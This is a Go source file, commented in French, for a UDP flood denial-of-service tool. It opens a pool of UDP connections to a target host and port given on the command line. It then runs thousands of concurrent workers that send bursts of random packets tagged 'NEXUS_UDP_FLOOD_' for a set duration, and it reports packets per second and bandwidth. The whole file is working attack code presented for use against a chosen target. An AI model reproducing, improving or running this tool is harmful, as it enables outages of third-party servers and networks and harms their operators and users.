package main

import (
	"flag"
	"fmt"
	"math/rand"
	"net"
	"os"
	"runtime"
	"sync"
	"sync/atomic"
	"time"
)

// Configuration optimisée et simple
const (
	MAX_WORKERS       = 5000        // Nombre de workers optimisé
	BUFFER_SIZE       = 8192        // Taille de buffer optimale
	STATS_INTERVAL    = 500 * time.Millisecond
	CONNECTION_POOL   = 500         // Pool de connexions
	PACKET_VARIANTS   = 10          // Variantes de packets
)

// Statistiques atomiques
type Stats struct {
	packetsSent int64
	bytesSent   int64
	errors      int64
	startTime   time.Time
}

// Pool de connexions UDP simple et efficace
type UDPConnPool struct {
	conns chan *net.UDPConn
	addr  *net.UDPAddr
	size  int
}

func NewUDPConnPool(addr *net.UDPAddr, size int) *UDPConnPool {
	pool := &UDPConnPool{
		conns: make(chan *net.UDPConn, size),
		addr:  addr,
		size:  size,
	}
	
	// Pré-créer les connexions avec optimisations
	fmt.Printf("Création de %d connexions UDP optimisées...\n", size)
	for i := 0; i < size; i++ {
		if conn, err := net.DialUDP("udp", nil, addr); err == nil {
			// Optimisations de base
			conn.SetWriteBuffer(1024 * 1024) // 1MB buffer
			pool.conns <- conn
		}
	}
	
	return pool
}

func (p *UDPConnPool) Get() *net.UDPConn {
	select {
	case conn := <-p.conns:
		return conn
	default:
		// Créer une nouvelle connexion si nécessaire
		if conn, err := net.DialUDP("udp", nil, p.addr); err == nil {
			conn.SetWriteBuffer(1024 * 1024)
			return conn
		}
		return nil
	}
}

func (p *UDPConnPool) Put(conn *net.UDPConn) {
	if conn == nil {
		return
	}
	
	select {
	case p.conns <- conn:
		// Connexion remise dans le pool
	default:
		// Pool plein, fermer la connexion
		conn.Close()
	}
}

func (p *UDPConnPool) Close() {
	close(p.conns)
	for conn := range p.conns {
		conn.Close()
	}
}

// Génération de données optimisée
func generatePayload(size int) []byte {
	payload := make([]byte, size)
	
	// Remplissage rapide avec pattern optimisé
	for i := 0; i < size; i += 64 {
		if i+63 < size {
			// Remplissage par blocs de 64 bytes
			for j := 0; j < 64; j++ {
				payload[i+j] = byte(rand.Intn(256))
			}
		} else {
			// Remplir les bytes restants
			for j := i; j < size; j++ {
				payload[j] = byte(rand.Intn(256))
			}
		}
	}
	
	// Signature d'attaque
	if size >= 20 {
		copy(payload[:20], []byte("NEXUS_UDP_FLOOD_"))
	}
	
	return payload
}

// Worker UDP optimisé et simple
func udpWorker(pool *UDPConnPool, stats *Stats, stopChan <-chan struct{}, workerID int) {
	// Pré-générer les variantes de packets
	packetVariants := make([][]byte, PACKET_VARIANTS)
	for i := range packetVariants {
		size := 1024 + rand.Intn(2048) // Packets de 1-3KB
		packetVariants[i] = generatePayload(size)
	}
	
	// Compteurs locaux pour réduire les appels atomiques
	var localPackets, localBytes, localErrors int64
	
	for {
		select {
		case <-stopChan:
			// Mettre à jour les stats finales
			atomic.AddInt64(&stats.packetsSent, localPackets)
			atomic.AddInt64(&stats.bytesSent, localBytes)
			atomic.AddInt64(&stats.errors, localErrors)
			return
		default:
			// Envoi principal avec pool de connexions
			conn := pool.Get()
			if conn == nil {
				localErrors++
				continue
			}
			
			// Envoi par rafales pour optimiser le débit
			for burst := 0; burst < 20; burst++ {
				// Sélectionner une variante de packet
				packet := packetVariants[rand.Intn(len(packetVariants))]
				
				// Envoi du packet
				if _, err := conn.Write(packet); err == nil {
					localPackets++
					localBytes += int64(len(packet))
				} else {
					localErrors++
				}
			}
			
			// Remettre la connexion dans le pool
			pool.Put(conn)
			
			// Mise à jour périodique des stats locales
			if localPackets%100 == 0 {
				atomic.AddInt64(&stats.packetsSent, localPackets)
				atomic.AddInt64(&stats.bytesSent, localBytes)
				atomic.AddInt64(&stats.errors, localErrors)
				localPackets, localBytes, localErrors = 0, 0, 0
			}
		}
	}
}

// Gestionnaire de statistiques
func statsManager(stats *Stats, duration int, stopChan chan struct{}) {
	ticker := time.NewTicker(STATS_INTERVAL)
	defer ticker.Stop()
	
	for {
		select {
		case <-ticker.C:
			elapsed := time.Since(stats.startTime).Seconds()
			if elapsed >= float64(duration) {
				close(stopChan)
				return
			}
			
			currentPackets := atomic.LoadInt64(&stats.packetsSent)
			currentBytes := atomic.LoadInt64(&stats.bytesSent)
			currentErrors := atomic.LoadInt64(&stats.errors)
			
			pps := float64(currentPackets) / elapsed
			mbps := float64(currentBytes) / 1024 / 1024 / elapsed
			gbSent := float64(currentBytes) / 1024 / 1024 / 1024
			
			// Affichage des statistiques
			fmt.Printf("\rUDP Flood: %d packets | %.0f PPS | %.1f MB/s | %.2f GB | Errors: %d | Time: %.1fs",
				currentPackets, pps, mbps, gbSent, currentErrors, elapsed)
		case <-stopChan:
			return
		}
	}
}

// Optimisations système
func optimizeSystem() {
	// Utiliser tous les cœurs CPU disponibles
	runtime.GOMAXPROCS(runtime.NumCPU())
	
	// Optimisations réseau
	os.Setenv("GODEBUG", "netdns=go")
	
	fmt.Printf("Optimisations système appliquées:\n")
	fmt.Printf("   CPU threads: %d\n", runtime.NumCPU())
	fmt.Printf("   DNS: Go natif\n\n")
}

func main() {
	// Paramètres en ligne de commande
	var target string
	var port int
	var duration int
	var workers int
	var packetSize int
	
	flag.StringVar(&target, "target", "example.com", "Cible à attaquer")
	flag.IntVar(&port, "port", 80, "Port de la cible")
	flag.IntVar(&duration, "duration", 60, "Durée de l'attaque en secondes")
	flag.IntVar(&workers, "workers", MAX_WORKERS, "Nombre de workers")
	flag.IntVar(&packetSize, "size", BUFFER_SIZE, "Taille des packets en bytes")
	flag.Parse()
	
	// Vérifications
	if target == "" {
		fmt.Println("Erreur: La cible doit être spécifiée avec -target")
		os.Exit(1)
	}
	
	if workers <= 0 || workers > 10000 {
		fmt.Printf("Nombre de workers ajusté à %d (limite: 10000)\n", MAX_WORKERS)
		workers = MAX_WORKERS
	}
	
	// Optimisations système
	optimizeSystem()
	
	// Nettoyage de la target
	cleanTarget := target
	if len(cleanTarget) > 7 && cleanTarget[:7] == "http://" {
		cleanTarget = cleanTarget[7:]
	} else if len(cleanTarget) > 8 && cleanTarget[:8] == "https://" {
		cleanTarget = cleanTarget[8:]
	}
	
	// Résolution de l'adresse
	addr, err := net.ResolveUDPAddr("udp", fmt.Sprintf("%s:%d", cleanTarget, port))
	if err != nil {
		fmt.Printf("Erreur de résolution: %v\n", err)
		os.Exit(1)
	}
	
	fmt.Printf("UDP FLOOD GO - ATTACK OPTIMISÉ\n")
	fmt.Printf("Cible: %s:%d\n", cleanTarget, port)
	fmt.Printf("Durée: %d secondes\n", duration)
	fmt.Printf("Workers: %d\n", workers)
	fmt.Printf("Taille packets: %d bytes\n", packetSize)
	fmt.Printf("Optimisations: Pool connexions, Rafales, Variantes packets\n\n")
	
	// Initialisation des statistiques
	stats := &Stats{
		startTime: time.Now(),
	}
	
	// Création du pool de connexions
	pool := NewUDPConnPool(addr, CONNECTION_POOL)
	defer pool.Close()
	
	// Canal d'arrêt
	stopChan := make(chan struct{})
	
	// Démarrage des workers
	var wg sync.WaitGroup
	fmt.Printf("Lancement de %d workers UDP...\n", workers)
	
	startTime := time.Now()
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func(workerID int) {
			defer wg.Done()
			udpWorker(pool, stats, stopChan, workerID)
		}(i)
	}
	
	// Gestionnaire de statistiques
	go statsManager(stats, duration, stopChan)
	
	// Attendre la durée spécifiée
	time.Sleep(time.Duration(duration) * time.Second)
	
	// Arrêt propre
	close(stopChan)
	wg.Wait()
	
	// Statistiques finales
	elapsed := time.Since(startTime).Seconds()
	finalPPS := float64(atomic.LoadInt64(&stats.packetsSent)) / elapsed
	finalMBPS := float64(atomic.LoadInt64(&stats.bytesSent)) / 1024 / 1024 / elapsed
	finalGB := float64(atomic.LoadInt64(&stats.bytesSent)) / 1024 / 1024 / 1024
	
	fmt.Printf("\n\nUDP FLOOD ATTACK TERMINÉ\n")
	fmt.Printf("Statistiques finales:\n")
	fmt.Printf("   Total packets: %d\n", atomic.LoadInt64(&stats.packetsSent))
	fmt.Printf("   PPS moyen: %.0f packets/s\n", finalPPS)
	fmt.Printf("   Données: %.2f GB (%.1f MB)\n", finalGB, float64(atomic.LoadInt64(&stats.bytesSent))/1024/1024)
	fmt.Printf("   Débit: %.1f MB/s\n", finalMBPS)
	fmt.Printf("   Erreurs: %d\n", atomic.LoadInt64(&stats.errors))
	fmt.Printf("   Durée: %.1f secondes\n", elapsed)
	
	if atomic.LoadInt64(&stats.packetsSent) > 0 {
		efficiency := (1 - float64(atomic.LoadInt64(&stats.errors))/float64(atomic.LoadInt64(&stats.packetsSent))) * 100
		fmt.Printf("   Efficacité: %.1f%%\n", efficiency)
	}
	
	// Informations système
	fmt.Printf("\nInformations système:\n")
	fmt.Printf("   Goroutines finales: %d\n", runtime.NumGoroutine())
	fmt.Printf("   CPU threads: %d\n", runtime.NumCPU())
	fmt.Printf("   Mode: UDP Flood optimisé\n")
}
